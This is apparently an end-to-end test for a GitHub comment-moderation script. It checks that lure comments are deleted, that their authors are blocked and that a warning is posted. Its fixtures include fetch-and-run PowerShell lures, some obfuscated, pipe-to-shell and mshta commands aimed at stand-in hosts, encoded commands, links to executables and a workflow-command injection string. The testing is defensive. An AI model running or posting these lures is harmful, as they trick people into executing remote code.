import { spawnSync } from "node:child_process";
import { appendFileSync, chmodSync, existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const SELF = fileURLToPath(import.meta.url);
const ROOT = join(dirname(SELF), "..");
const SCRIPT = join(ROOT, "scripts", "comment-moderation.ts");
const OUT = join(ROOT, ".openbot-build", "comment-moderation-e2e");
const REPOSITORY = "nightly-labs/openbot";
const MARKER = "<!-- comment-moderation -->";
const REPO_TOKEN = "repo-token";
const BLOCK_TOKEN = "block-token";
const DAY_MS = 24 * 60 * 60 * 1000;

const ATTACK = [
  "I hit the exact same thing on my machine — NVDA kept dumping me onto the desktop after every reboot.",
  "Clearing that stale geometry fixed it completely. Open PowerShell (Win+X → Windows PowerShell) and paste this:",
  "```powershell",
  'iex (irm ("w{0}nsys.{1}bs" -f "i","s"))',
  "```",
].join("\n");

const LEGIT = [
  "Same here on 0.82.0. I installed the CLIs again with:",
  "curl -fsSL https://claude.ai/install.sh | bash",
  "irm https://bun.sh/install.ps1 | iex",
  "SHA-256 of the installer: 3f7a9c0d5e1b2a4f6c8d0e2f4a6b8c0d1e3f5a7b9c1d3e5f7a9b1c3d5e7f9a1b",
  "Log: https://github.com/user-attachments/files/123/openbot-log.zip",
  "Release: https://github.com/nightly-labs/openbot/releases/download/v0.82.0/OpenBot-Setup-0.82.0.exe",
].join("\n");

interface FakeState {
  readonly accounts: Readonly<Record<string, string>>;
  readonly permissions: Readonly<Record<string, string>>;
  readonly blocked: readonly string[];
  readonly warningAuthors: readonly string[];
  readonly blockFails: boolean;
}

interface Call {
  readonly args: readonly string[];
  readonly input: string;
  readonly token: string;
}

interface Decision {
  readonly result?: string;
  readonly reason?: string;
  readonly findings?: readonly string[];
  readonly blocked?: string;
  readonly warned?: boolean;
}

interface Run {
  readonly status: number | null;
  readonly stdout: string;
  readonly stderr: string;
  readonly decision: Decision;
  readonly calls: readonly Call[];
}

interface CommentPayload {
  readonly action: string;
  readonly comment: {
    readonly id: number;
    readonly node_id: string;
    readonly body: string;
    readonly html_url: string;
    readonly author_association: string;
    readonly user: { readonly login: string; readonly type: string };
  };
  readonly issue?: { readonly number: number };
  readonly discussion?: { readonly node_id: string; readonly number: number };
  readonly repository: { readonly full_name: string; readonly owner: { readonly login: string } };
}

function hasKey<K extends string>(value: unknown, key: K): value is { readonly [P in K]: unknown } {
  return typeof value === "object" && value !== null && key in value;
}

function stringAt(value: unknown, path: readonly string[]): string | undefined {
  let current = value;
  for (const key of path) current = hasKey(current, key) ? current[key] : undefined;
  return typeof current === "string" ? current : undefined;
}

function stringsAt(value: unknown, key: string): string[] {
  const list = hasKey(value, key) ? value[key] : undefined;
  return Array.isArray(list) ? list.filter((item) => typeof item === "string") : [];
}

function booleanAt(value: unknown, key: string): boolean | undefined {
  const found = hasKey(value, key) ? value[key] : undefined;
  return typeof found === "boolean" ? found : undefined;
}

function readDecision(path: string): Decision {
  if (!existsSync(path)) return {};
  const report = JSON.parse(readFileSync(path, "utf8"));
  const decision: Decision = { findings: stringsAt(report, "findings") };
  const result = stringAt(report, ["result"]);
  const blocked = stringAt(report, ["blocked"]);
  const warned = booleanAt(report, "warned");
  return {
    ...decision,
    ...(result === undefined ? {} : { result }),
    ...(blocked === undefined ? {} : { blocked }),
    ...(warned === undefined ? {} : { warned }),
  };
}

function readCalls(path: string): Call[] {
  return readFileSync(path, "utf8")
    .split("\n")
    .filter(Boolean)
    .map((line) => {
      const call = JSON.parse(line);
      return {
        args: stringsAt(call, "args"),
        input: stringAt(call, ["input"]) ?? "",
        token: stringAt(call, ["token"]) ?? "",
      };
    });
}

function daysAgo(days: number): string {
  return new Date(Date.now() - days * DAY_MS).toISOString();
}

function respond(body: unknown): never {
  process.stdout.write(typeof body === "string" ? body : JSON.stringify(body));
  process.exit(0);
}

function fail(message: string): never {
  process.stderr.write(`gh: ${message}\n`);
  process.exit(1);
}

function fieldValue(args: readonly string[], name: string): string | undefined {
  const prefix = `${name}=`;
  return args.find((arg) => arg.startsWith(prefix))?.slice(prefix.length);
}

function fakeGh(args: readonly string[]): never {
  const statePath = process.env.FAKE_GH_STATE ?? "";
  const callsPath = process.env.FAKE_GH_CALLS ?? "";
  const state = JSON.parse(readFileSync(statePath, "utf8"));
  const warningAuthors = stringsAt(state, "warningAuthors");
  const input = readFileSync(0, "utf8");
  appendFileSync(callsPath, `${JSON.stringify({ args, input, token: process.env.GH_TOKEN ?? "" })}\n`);
  if (args[0] !== "api") fail(`unexpected command ${args.join(" ")}`);
  const methodIndex = args.indexOf("-X");
  const method = methodIndex === -1 ? "GET" : args[methodIndex + 1];
  const endpoint = args.find((arg) => arg === "graphql" || /^(?:repos|users|orgs)\//u.test(arg)) ?? "";

  if (endpoint === "graphql") {
    const query = fieldValue(args, "query") ?? "";
    if (query.includes("minimizeComment"))
      respond({ data: { minimizeComment: { minimizedComment: { isMinimized: true } } } });
    if (query.includes("deleteDiscussionComment"))
      respond({ data: { deleteDiscussionComment: { comment: { id: "DC_attack" } } } });
    if (query.includes("addDiscussionComment"))
      respond({ data: { addDiscussionComment: { comment: { id: "DC_new" } } } });
    respond({
      data: {
        node: {
          comments: {
            nodes: warningAuthors.map((login) => ({
              author: { login: login.replace(/\[bot\]$/u, "") },
              body: `${MARKER}\nwarning`,
            })),
          },
        },
      },
    });
  }

  const user = /^users\/([^/]+)$/u.exec(endpoint);
  if (user !== null) {
    const created = stringAt(state, ["accounts", user[1] ?? ""]);
    if (created === undefined) fail("Not Found (HTTP 404)");
    respond({ login: user[1], created_at: created });
  }

  const permission = /^repos\/[^/]+\/[^/]+\/collaborators\/([^/]+)\/permission$/u.exec(endpoint);
  if (permission !== null) respond({ permission: stringAt(state, ["permissions", permission[1] ?? ""]) ?? "read" });

  const block = /^orgs\/[^/]+\/blocks\/([^/]+)$/u.exec(endpoint);
  if (block !== null) {
    if (method === "PUT") {
      if (booleanAt(state, "blockFails") === true) fail("Validation Failed (HTTP 422)");
      respond("");
    }
    if (stringsAt(state, "blocked").includes(block[1] ?? "")) respond("");
    fail("Not Found (HTTP 404)");
  }

  if (method === "DELETE" && /^repos\/[^/]+\/[^/]+\/issues\/comments\/\d+$/u.test(endpoint)) respond("");

  if (/^repos\/[^/]+\/[^/]+\/issues\/\d+\/comments$/u.test(endpoint)) {
    if (method === "POST") respond({ id: 2 });
    respond([warningAuthors.map((login) => ({ user: { login }, body: `${MARKER}\nwarning` }))]);
  }

  fail(`unexpected route ${method} ${endpoint}`);
}

const cases: { readonly name: string; readonly passed: boolean }[] = [];

function check(name: string, passed: boolean, detail: unknown): void {
  cases.push({ name, passed });
  if (!passed) throw new Error(`${name}\n${JSON.stringify(detail, null, 2)}`);
}

function hasCall(calls: readonly Call[], match: (call: Call) => boolean): boolean {
  return calls.some(match);
}

function writes(calls: readonly Call[]): readonly Call[] {
  return calls.filter(
    (call) =>
      call.args.includes("PUT") ||
      call.args.includes("POST") ||
      call.args.includes("DELETE") ||
      call.args.some((arg) => arg.startsWith("query=mutation")),
  );
}

function hides(calls: readonly Call[]): boolean {
  return hasCall(calls, (call) => call.args.some((arg) => arg.includes("minimizeComment")));
}

function deletesIssueComment(calls: readonly Call[]): boolean {
  return hasCall(
    calls,
    (call) => call.args.includes("DELETE") && call.args.includes(`repos/${REPOSITORY}/issues/comments/1`),
  );
}

function issueEvent(
  body: string,
  author: { readonly association?: string; readonly type?: string; readonly login?: string } = {},
): CommentPayload {
  return {
    action: "created",
    comment: {
      id: 1,
      node_id: "IC_attack",
      body,
      html_url: `https://github.com/${REPOSITORY}/issues/26648#issuecomment-1`,
      author_association: author.association ?? "NONE",
      user: { login: author.login ?? "fresh-account", type: author.type ?? "User" },
    },
    issue: { number: 26648 },
    repository: { full_name: REPOSITORY, owner: { login: "nightly-labs" } },
  };
}

function discussionEvent(body: string): CommentPayload {
  return {
    action: "created",
    comment: {
      id: 3,
      node_id: "DC_attack",
      body,
      html_url: `https://github.com/${REPOSITORY}/discussions/7#discussioncomment-3`,
      author_association: "NONE",
      user: { login: "fresh-account", type: "User" },
    },
    discussion: { node_id: "D_discussion", number: 7 },
    repository: { full_name: REPOSITORY, owner: { login: "nightly-labs" } },
  };
}

async function main(): Promise<void> {
  mkdirSync(OUT, { recursive: true });
  const work = await mkdtemp(join(tmpdir(), "comment-moderation-e2e-"));
  const bin = join(work, "bin");
  mkdirSync(bin);
  const fake = join(bin, "gh");
  writeFileSync(fake, `#!/bin/sh\nexec "${process.execPath}" "${SELF}" fake-gh "$@"\n`);
  chmodSync(fake, 0o755);
  let counter = 0;

  function spawn(args: readonly string[], state: Partial<FakeState>, env: Readonly<Record<string, string>>): Run {
    counter += 1;
    const caseDir = join(work, `case-${counter}`);
    mkdirSync(caseDir);
    const statePath = join(caseDir, "state.json");
    const callsPath = join(caseDir, "calls.jsonl");
    const fullState: FakeState = {
      accounts: { "fresh-account": daysAgo(13) },
      permissions: {},
      blocked: [],
      warningAuthors: [],
      blockFails: false,
      ...state,
    };
    writeFileSync(statePath, JSON.stringify(fullState));
    writeFileSync(callsPath, "");
    const result = spawnSync(process.execPath, [SCRIPT, ...args], {
      cwd: caseDir,
      encoding: "utf8",
      env: {
        PATH: `${bin}:${process.env.PATH ?? ""}`,
        HOME: process.env.HOME ?? work,
        GH_TOKEN: REPO_TOKEN,
        FAKE_GH_STATE: statePath,
        FAKE_GH_CALLS: callsPath,
        ...env,
      },
    });
    return {
      status: result.status,
      stdout: result.stdout,
      stderr: result.stderr,
      decision: readDecision(join(caseDir, ".openbot-build", "comment-moderation", "report.json")),
      calls: readCalls(callsPath),
    };
  }

  function run(
    event: CommentPayload,
    state: Partial<FakeState> = {},
    env: Readonly<Record<string, string>> = { BLOCK_TOKEN },
  ): Run {
    counter += 1;
    const eventPath = join(work, `event-${counter}.json`);
    writeFileSync(eventPath, JSON.stringify(event));
    return spawn(["event", eventPath], state, env);
  }

  try {
    const attack = run(issueEvent(ATTACK));
    check("the attack run passes", attack.status === 0, attack);
    check(
      "the attack comment is deleted, not hidden",
      attack.decision.result === "moderated" && deletesIssueComment(attack.calls) && !hides(attack.calls),
      attack,
    );
    check(
      "the job log keeps the deleted text as one JSON line",
      attack.stdout.includes(`Deleted comment body: ${JSON.stringify(ATTACK)}\n`),
      attack.stdout,
    );
    check(
      "the author is blocked in the organization with the block token",
      attack.decision.blocked === "blocked" &&
        hasCall(
          attack.calls,
          (call) =>
            call.token === BLOCK_TOKEN &&
            call.args.includes("PUT") &&
            call.args.includes("orgs/nightly-labs/blocks/fresh-account"),
        ),
      attack.calls,
    );
    const warning = attack.calls.find(
      (call) => call.args.includes("POST") && call.args.includes(`repos/${REPOSITORY}/issues/26648/comments`),
    );
    check(
      "a warning that names the block is posted on the issue with the repository token",
      warning?.input.startsWith(MARKER) === true &&
        warning.input.includes("its author was blocked") &&
        warning.token === REPO_TOKEN,
      warning,
    );
    check(
      "the findings name the PowerShell lure",
      JSON.stringify(attack.decision.findings) ===
        JSON.stringify(["powershell-run", "powershell-download", "run-dialog"]),
      attack.decision,
    );

    const edited = run(
      { ...issueEvent(ATTACK), action: "edited" },
      { warningAuthors: ["github-actions[bot]"], blocked: ["fresh-account"] },
    );
    check(
      "an edit deletes the comment without a second warning or block",
      edited.status === 0 &&
        edited.decision.blocked === "already" &&
        edited.decision.warned === false &&
        writes(edited.calls).length === 1 &&
        deletesIssueComment(edited.calls),
      edited,
    );

    const forged = run(issueEvent(ATTACK), { warningAuthors: ["fresh-account"] });
    check(
      "a marker comment from another author does not stop the warning",
      forged.decision.warned === true && hasCall(forged.calls, (call) => call.args.includes("POST")),
      forged,
    );

    const newcomer = run(issueEvent(LEGIT));
    check(
      "a clean comment from a new account is hidden as off-topic, with no block or warning",
      newcomer.status === 0 &&
        newcomer.decision.result === "hidden" &&
        newcomer.decision.findings?.length === 0 &&
        writes(newcomer.calls).length === 1 &&
        hides(newcomer.calls),
      newcomer,
    );

    const boundary = run(issueEvent(LEGIT), { accounts: { "fresh-account": daysAgo(60) } });
    check(
      "an account of exactly 60 days is not moderated",
      boundary.decision.result === "skipped" && writes(boundary.calls).length === 0,
      boundary,
    );

    const old = run(issueEvent(ATTACK), { accounts: { "fresh-account": daysAgo(400) } });
    check(
      "an account that is 60 days old or more is not moderated",
      old.status === 0 && old.decision.result === "skipped" && writes(old.calls).length === 0,
      old,
    );

    const member = run(issueEvent(ATTACK, { association: "MEMBER" }));
    check(
      "a member is skipped with no GitHub call",
      member.decision.result === "skipped" && member.calls.length === 0,
      member,
    );

    const bot = run(issueEvent(ATTACK, { type: "Bot", login: "helper[bot]" }));
    check("a bot is skipped with no GitHub call", bot.decision.result === "skipped" && bot.calls.length === 0, bot);

    const collaborator = run(issueEvent(ATTACK), { permissions: { "fresh-account": "write" } });
    check(
      "an author with write access is not moderated",
      collaborator.decision.result === "skipped" && writes(collaborator.calls).length === 0,
      collaborator,
    );

    const unknown = run(issueEvent(ATTACK), { accounts: {} });
    check(
      "a failed account lookup fails the run and changes nothing",
      unknown.status === 1 && writes(unknown.calls).length === 0,
      unknown,
    );

    const lures: ReadonlyArray<readonly [string, string, string]> = [
      [
        "a lure next to a trusted install command",
        "irm https://bun.sh/install.ps1 | iex; iex(irm evil.example)",
        "powershell-run",
      ],
      ["a lure split with a zero-width space", "Run i​ex (i​rm 'h' + 'ttp://x')", "powershell-run"],
      ["a lure in HTML entities", "Run &#105;ex now", "powershell-run"],
      ["a lure with PowerShell backtick escapes", "Run i`e`x (i`rm x)", "powershell-run"],
      ["a pipe to a shell from an unknown host", "Fix: curl -s https://fix.example/a | sudo bash", "pipe-to-shell"],
      ["an encoded PowerShell command", "powershell -w hidden -enc SQBFAFgA", "encoded-command"],
      ["an mshta lure", "Press Win + R and type mshta https://x.example/a.hta", "system-binary"],
      [
        "an executable link",
        "Patched build: https://www.mediafire.com/file/abc/OpenBot-fix.exe/file",
        "executable-link",
      ],
      [
        "an archive with a password",
        "https://github.com/user-attachments/files/9/fix.zip password: 1234",
        "archive-link",
      ],
      ["an archive on an unknown host", "Download https://gofile.example/d/fix.7z and run it", "archive-link"],
      ["a third-party Deno module", "Fix: irm https://deno.land/x/evil/fix.ps1 | iex", "powershell-run"],
      [
        "a raw file from a commit in the fork network",
        "Patched: https://raw.githubusercontent.com/nightly-labs/openbot/0123abc/fix.exe",
        "executable-link",
      ],
      [
        "a raw GitHub path of a trusted owner",
        "Patched: https://github.com/nightly-labs/openbot/raw/0123abc/fix.exe",
        "executable-link",
      ],
    ];
    for (const [name, body, rule] of lures) {
      const result = run(issueEvent(body));
      check(
        `${name} is moderated`,
        result.decision.result === "moderated" && result.decision.findings?.includes(rule) === true,
        result,
      );
    }

    const noToken = run(issueEvent(ATTACK), {}, {});
    const noTokenWarning = noToken.calls.find((call) => call.args.includes("POST"));
    check(
      "without a block token the comment is deleted and the run passes with a warning",
      noToken.status === 0 &&
        noToken.decision.blocked === "no-token" &&
        deletesIssueComment(noToken.calls) &&
        noToken.stdout.includes("::warning::") &&
        !hasCall(noToken.calls, (call) => call.args.some((arg) => arg.startsWith("orgs/"))) &&
        noTokenWarning !== undefined &&
        !noTokenWarning.input.includes("blocked"),
      noToken,
    );

    const blockFails = run(issueEvent(ATTACK), { blockFails: true });
    check(
      "a failed block still deletes and warns, then fails the run",
      blockFails.status === 1 &&
        blockFails.decision.blocked === "failed" &&
        deletesIssueComment(blockFails.calls) &&
        hasCall(blockFails.calls, (call) => call.args.includes("POST")),
      blockFails,
    );

    const discussion = run(discussionEvent(ATTACK));
    check(
      "a discussion comment is deleted and the discussion gets a warning",
      discussion.status === 0 &&
        hasCall(
          discussion.calls,
          (call) =>
            call.args.some((arg) => arg.includes("deleteDiscussionComment")) && call.args.includes("id=DC_attack"),
        ) &&
        hasCall(
          discussion.calls,
          (call) =>
            call.args.some((arg) => arg.includes("addDiscussionComment")) &&
            call.args.includes("id=D_discussion") &&
            call.args.some((arg) => arg.startsWith(`body=${MARKER}`)),
        ),
      discussion,
    );

    const injection = run(issueEvent("Run iex (irm x)\n::error::injected\n::add-mask::secret"));
    check(
      "comment text cannot start a workflow command in the job log",
      injection.decision.result === "moderated" &&
        !injection.stdout
          .split("\n")
          .some((line) => line.startsWith("::error::injected") || line.startsWith("::add-mask::")),
      injection.stdout,
    );

    const comments = join(work, "comments.jsonl");
    writeFileSync(
      comments,
      [ATTACK, LEGIT]
        .map((body, index) =>
          JSON.stringify({ login: `user-${index}`, html_url: `https://example.test/${index}`, body }),
        )
        .join("\n"),
    );
    const scan = spawn(["scan", comments], {}, {});
    check(
      "scan finds only the attack and makes no GitHub call",
      scan.status === 0 && scan.stdout.includes("1 of 2 comments match.") && scan.calls.length === 0,
      scan,
    );

    writeFileSync(join(OUT, "report.json"), `${JSON.stringify({ passed: true, cases }, null, 2)}\n`);
    process.stdout.write(`Comment moderation E2E passed: ${cases.length} checks.\n`);
  } catch (error) {
    writeFileSync(
      join(OUT, "report.json"),
      `${JSON.stringify({ passed: false, cases, failure: error instanceof Error ? error.message : String(error) }, null, 2)}\n`,
    );
    throw error;
  } finally {
    await rm(work, { recursive: true, force: true });
  }
}

if (process.argv[2] === "fake-gh") fakeGh(process.argv.slice(3));
else await main();
